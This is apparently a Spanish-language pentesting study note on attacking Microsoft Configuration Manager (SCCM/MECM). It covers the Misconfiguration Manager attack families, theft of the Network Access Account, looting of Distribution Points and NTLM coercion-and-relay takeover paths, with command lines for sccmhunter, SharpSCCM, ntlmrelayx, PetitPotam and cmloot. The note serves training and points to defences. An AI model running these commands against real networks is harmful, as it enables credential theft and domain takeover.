---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "SCCM/MECM como superficie de ataque: las seis familias de Misconfiguration Manager, el robo de la NAA, el saqueo de Distribution Points y los nueve caminos de site takeover"
Fecha de actualización: 2026-12-26
Nota previa: "[[53 - MSSQL en Active Directory]]"
Nota siguiente: "[[55 - Detección y OPSEC de MSSQL y SCCM]]"
Area: "[[AD MSSQL y SCCM.base|MSSQL y SCCM]]"
---

<mark style="background: #ADCCFFA6;">`Microsoft Configuration Manager` (MECM, antes SCCM) gestiona el despliegue de software y parches a miles de equipos</mark>. Esa posición privilegiada —cuentas con acceso a todo el parque, credenciales almacenadas, un servidor que todos obedecen— lo convierte en una de las superficies de escalada más jugosas de un AD empresarial, y una que CRTO (v2) cubre. Es territorio relativamente nuevo: la investigación madura (el proyecto **Misconfiguration Manager** de SpecterOps) es de 2023-2024.

> [!tip]+ La invocación real
> Los cuatro módulos de `sccmhunter` en orden, con el aviso de que la autenticación NTLM del módulo `admin` está bloqueada desde la versión 2509: [[67b - Arsenal AD - las invocaciones que importan]].

# La taxonomía: seis familias de ataque, tres de defensa

Misconfiguration Manager ordena los ataques en familias, que es como conviene pensarlos:

| Familia | Qué agrupa, en palabras del proyecto |
| --- | --- |
| **RECON** | «performing reconnaissance against SCCM infrastructure or using SCCM to conduct further reconnaissance» |
| **CRED** | «primarily abuse credential access» — y «often lead to direct hierarchy takeover or domain compromise» |
| **ELEVATE** | «can be used for either local or domain privilege escalation» |
| **EXEC** | «execute commands, scripts, code, etc. on a remote target» usando la funcionalidad nativa |
| **COERCE** | «the various ways to coerce NTLM authentication from SCCM accounts» |
| **TAKEOVER** | «the various steps necessary to compromise an SCCM hierarchy» |

<mark style="background: #FFB8EBA6;">`COERCE` es la familia que más se olvida</mark> y la que alimenta a todas las demás: `COERCE-1` (coerción por CMPivot) y `COERCE-2` (coerción por CcmExec). Del lado defensivo hay otras tres —`CANARY`, `DETECT` y `PREVENT`— que son material directo de informe ([[55 - Detección y OPSEC de MSSQL y SCCM]]).

> [!important]+ Los números no indican importancia, salvo en TAKEOVER
> Un detalle del propio proyecto que ahorra tiempo: para la mayoría de familias, «a higher or lower number does **not** represent our opinion of the item's importance». <mark style="background: #8000E1A6;">La excepción son los TAKEOVER, que sí van «ordered in descending order of likelihood based on system defaults»</mark> — es decir, `TAKEOVER-1` es el que más probablemente funcione en una instalación por defecto. Pruébalos en orden en vez de elegir al azar.
# CRED — robar la Network Access Account

<mark style="background: #FFB86CA6;">La NAA es una cuenta de dominio que el cliente usa **cuando no puede usar su propia cuenta de equipo** para acceder al contenido de un punto de distribución</mark> — en palabras de Microsoft, «a Configuration Manager client first tries to use its computer account to download the content. If it fails, it then automatically tries the network access account», y aplica sobre todo a «workgroup clients and computers from untrusted domains». Lo que la hace atacable es que SCCM la distribuye a los clientes dentro de sus políticas. El ataque clásico: **registra un dispositivo falso** (o usa uno comprometido), pide su política al MP y extrae la NAA cifrada (recuperable con DPAPI local):

```shell-session
# sccmhunter (Linux): recon + harvest de la jerarquía y credenciales
$ python3 sccmhunter.py find -u forend -p Klmcargo2 -d inlanefreight.local -dc-ip 172.16.5.5
$ python3 sccmhunter.py http -u forend -p Klmcargo2 -d inlanefreight.local  # policies / NAA
```

```powershell
# SharpSCCM (Windows): solicita la política y extrae secretos
.\SharpSCCM.exe get secrets
```

> [!warning]+ HTTP-only está **retirado**, no deprecado — y la NAA sigue viva
> Aquí circulan dos imprecisiones que conviene deshacer, porque llevan a conclusiones opuestas.
>
> **La primera: el modo HTTP-only ya no es «deprecado», es retirado.** La página oficial de funciones retiradas no lo lista en la tabla de deprecadas, sino en la de **«Unsupported and removed features»**, con esta fila: *«Sites that allow HTTP client communication. Configure the site for HTTPS or Enhanced HTTP.»* — anunciado en **marzo de 2021** y con el soporte retirado en <mark style="background: #FF5582A6;">«the first release after **April 1, 2024**»</mark>. Microsoft no da un número de versión: la redacción es deliberadamente por fecha, y <mark style="background: #FFB8EBA6;">la atribución a la **2509** que se repite por ahí es falsa</mark> — la 2509 existe, pero sus notas de versión no mencionan el cambio por ningún lado. Cita la fecha, no la versión.
>
> **La segunda, más importante: la NAA no ha muerto.** No aparece en la lista de retiradas ni está marcada como deprecada, y la documentación de cuentas la describe como vigente: *«a Configuration Manager client first tries to use its computer account to download the content. If it fails, it then automatically tries the network access account»*. Lo que dice es que bajo HTTPS o Enhanced HTTP un cliente de grupo de trabajo o unido a Entra *puede* acceder al contenido sin ella — no que deje de existir.
>
> Y hay una lista explícita de casos donde <mark style="background: #FFB86CA6;">la NAA **sigue siendo necesaria** incluso con eHTTP y PKI</mark>, que es justo donde hay que mirar:
>
> | Caso que aún la exige |
> | --- |
> | Multicast |
> | Secuencias de tareas con la opción de acceder al contenido directamente desde un DP |
> | El paso *Apply OS Image* con esa misma opción |
> | *Fallback* por SMB cuando falla la descarga HTTP/HTTPS, si el paquete se copia al recurso compartido |
> | El paso *Request State Store*, como alternativa |
> | La opción de ejecutar otro programa antes |
>
> <mark style="background: #8000E1A6;">Traducción operativa</mark>: el despliegue de sistema operativo es el reducto de la NAA. Un entorno moderno, en HTTPS y al día, **puede seguir teniendo NAA configurada** porque su OSD la necesita. Así que no la descartes por la versión del sitio: comprueba si está configurada, que es un dato que la propia política te dirá. Y la buena noticia para el defensor es simétrica — si tu OSD no usa ninguno de esos seis casos, puedes quitarla del todo.
>
> Donde la NAA no rinda, el foco se desplaza al **client push account**: si el *client push installation* está activo, coaccionas al site server para que intente instalar el cliente en tu host y **capturas o relayas** la autenticación de esa cuenta, que suele ser admin local de todo el parque.
# TAKEOVER — relay al site database

El ataque de impacto total: <mark style="background: #8000E1A6;">el **site server** (cuenta de máquina) es `db_owner` en la base de datos del sitio (MSSQL)</mark>. Si coaccionas al site server a autenticarse y **relayas** esa autenticación a su MSSQL, obtienes `db_owner` → control de la jerarquía SCCM → despliegue de código a cualquier equipo gestionado. Variantes (TAKEOVER-1…9) relayan al SMS Provider, al AdminService, a ADCS o a un site server pasivo de alta disponibilidad.

```shell-session
# Coerción del site server + relay a la site database (impacket)
$ impacket-ntlmrelayx -t 'mssql://SITEDB.inlanefreight.local' -smb2support -i
$ python3 PetitPotam.py <attacker-ip> <site-server-ip>   # coacción
```

Como en ADCS y RBCD, el patrón es **coerción → relay** ([[49 - Vulnerabilidades bleeding-edge]]); SCCM añade un destino nuevo (la base de datos del sitio) de altísimo valor.


## Los nueve TAKEOVER, en su orden

Todos son variantes de **coerción + relay**, y todos piden lo mismo: credenciales de usuario de dominio y acceso a la red interna.

| ID | Destino del relay |
| --- | --- |
| `TAKEOVER-1` | MSSQL de la site database remota |
| `TAKEOVER-2` | SMB de la site database remota |
| `TAKEOVER-3` | HTTP de AD CS ([[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)\|ESC8]]) |
| `TAKEOVER-4` | Del CAS al primary site server de origen |
| `TAKEOVER-5` | AdminService en un SMS Provider remoto |
| `TAKEOVER-6` | SMB del SMS Provider remoto |
| `TAKEOVER-7` | SMB entre el site server activo y el pasivo (alta disponibilidad) |
| `TAKEOVER-8` | HTTP a LDAP en un controlador de dominio |
| `TAKEOVER-9` | Enlaces de base de datos configurados con privilegios de DBA |

<mark style="background: #FFB86CA6;">El `TAKEOVER-7` es el que más se pasa por alto</mark>: una pareja de site servers en alta disponibilidad se autentican entre sí, y relayar de uno al otro no requiere coaccionar a nada externo. Y el `TAKEOVER-9` no es relay en absoluto, sino recorrer enlaces de base de datos — la misma técnica de [[53 - MSSQL en Active Directory]] aplicada a la jerarquía.

# CRED-6 — saquear los Distribution Points

La vía más silenciosa de todo SCCM y la que casi nunca se intenta. Los **Distribution Points** sirven el contenido que se despliega al parque: paquetes, scripts de instalación, ficheros de configuración. <mark style="background: #FF5582A6;">Y la gente mete credenciales en los scripts de instalación</mark>. El proyecto lo describe como «loot domain credentials, SSH keys, and more from SCCM Distribution Points (DP) and other site server shares».

```shell-session
$ python3 cmloot.py inlanefreight.local/forend:Klmcargo2@DP01.inlanefreight.local
$ sccm-http-looter -t http://DP01.inlanefreight.local
$ impacket-ntlmrelayx -t 'http://DP01.inlanefreight.local' --sccm --sccm-dp-dump
```

Dos detalles que lo hacen atractivo: se ataca por **SMB (445)** o por **HTTP (80/443)** indistintamente, y sobre los requisitos el proyecto dice que «credentials are likely to be required **but not always**» — <mark style="background: #8000E1A6;">hay Distribution Points legibles sin autenticar</mark>. Los ficheros que rinden son los de siempre: `XML`, `INI`, `CONFIG`, `PS1`, `VBS`.

Es, además, lectura pura: no registras un dispositivo falso, no coaccionas a nadie, no despliegas nada. Comparado con cualquier TAKEOVER, el coste de detección es ridículo para lo que a veces devuelve.

# CMPivot y despliegue

Con acceso a la consola o a la AdminService, <mark style="background: #FFB8EBA6;">**CMPivot** ejecuta consultas (y, por extensión, acciones) en tiempo real sobre los clientes</mark>, y el despliegue de aplicaciones/scripts permite empujar código a colecciones enteras — el equivalente SCCM del abuso de GPO, pero con el alcance de todo el parque gestionado.

> [!warning]+ Detección y OPSEC
> El registro de un dispositivo falso, la solicitud de políticas anómala y, sobre todo, la coerción del site server dejan rastro; el relay a MSSQL y el despliegue masivo son muy visibles. La telemetría y las mitigaciones (firmar/EPA para matar el relay, acotar el client push account, PKI en vez de NAA) están en [[55 - Detección y OPSEC de MSSQL y SCCM]].
>
> Fuentes: [Misconfiguration Manager (SpecterOps)](https://github.com/subat0mik/Misconfiguration-Manager), [sccmhunter](https://github.com/garrettfoster13/sccmhunter), [SharpSCCM](https://github.com/Mayyhem/SharpSCCM), [CMLoot](https://github.com/1njected/CMLoot), [sccm-http-looter](https://github.com/badsectorlabs/sccm-http-looter) y **ConfigManBearPig** (colector de OpenGraph para BloodHound que el propio proyecto recomienda: «run ConfigManBearPig and visualize the results in BloodHound for free»), [MECM 2509 / client push capture](https://www.subnetzero.net/2026/03/mecm-client-push-credential-capture/). Taxonomía, orden de los TAKEOVER y la descripción de CRED-6, citados del [índice de técnicas de Misconfiguration Manager](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/attack-techniques/README.md) (consultado 2026-12-26; su matriz defensiva se declara vigente a 2026-02-09). Coerción y relay en [[49 - Vulnerabilidades bleeding-edge]].
